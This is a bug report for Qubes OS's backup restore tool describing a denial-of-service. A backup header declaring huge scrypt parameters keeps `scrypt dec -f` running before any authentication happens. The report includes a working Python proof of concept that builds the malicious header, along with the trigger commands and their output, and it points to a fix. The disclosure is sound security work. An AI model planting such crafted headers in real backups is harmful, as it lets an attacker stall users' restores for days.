### Qubes OS release

R4.3 (`qubes-core-admin-client` 4.3.36)

### Brief summary

A backup file can keep a restore computing for as long as its header asks, before anything in the file has been authenticated. The user sees only "Checking backup content..." while it runs. Whoever can write the backup file can do this, for example the qube or the drive that stores it. Nothing is decrypted or restored, so this is a denial of service only.

### Steps to reproduce

1. Build a 207-byte header that declares `logN=14 r=8 p=2^24`:

```
python3 - <<'PY'
import hashlib, os, struct
h = b'scrypt\x00' + bytes([14]) + struct.pack('>II', 8, 1 << 24) + os.urandom(32)
h += hashlib.sha256(h).digest()[:16]
h += os.urandom(32)
open('backup-header.hmac', 'wb').write(h + os.urandom(207 - len(h)))
PY
```

2. Decrypt it the way the restore does, with `scrypt dec -f`, and then without `-f`:

```
echo test | timeout 30 scrypt dec -f --passphrase dev:stdin-once backup-header.hmac /dev/null; echo rc=$?
echo test | timeout 30 scrypt dec --passphrase dev:stdin-once backup-header.hmac /dev/null; echo rc=$?
```

### Expected behavior

The restore refuses such a header at once, as scrypt does by itself without `-f`.

### Actual behavior

With `-f`, scrypt is still running when `timeout` stops it after 30 seconds. Without `-f` it refuses at once:

```
rc=124
scrypt: Decrypting file would take too much CPU time
rc=1
```

### Additional information

The restore decrypts `backup-header.hmac` with `scrypt dec -f` before it has authenticated anything: [restore.py line 316](https://github.com/QubesOS/qubes-core-admin-client/blob/57a4b6c6baff05217abf071452da141e5a800f33/qubesadmin/backup/restore.py#L316) in 4.3.36. With `-f`, scrypt skips its own limits and does whatever work the file declares. The flag was added for #4683, where restores failed on slower machines, so removing it would bring that back.

On bare-metal R4.3.2, `qvm-backup-restore --verify-only` on a real backup whose header declares `p=2^14` was still at "Checking backup content..." when the test stopped it after 60 seconds. [Test record](https://github.com/faycalbaklouti/qubes-os-security-lab/blob/62208869ab45a66dab3aa808c10ffb7f7e4495b7/proofs/QubesOS__qubes-core-admin-client__545/README.md)

I didn't let a run finish. With `p=2^8` the first command of step 2 took 12 seconds on my machine, and each doubling of `p` doubled the time. At that rate `p=2^24` would take about nine days.

Fix: QubesOS/qubes-core-admin-client#545. It also covers #11383 and #11402.

Models used: finding by unknown, verification by Claude Opus 5.5 and Claude Fable 5.2, review by GPT 6.3 Astra, Gemini 4 Neon and Claude Opus 5.5, text by Claude Fable 5.2.

Written with AI assistance.
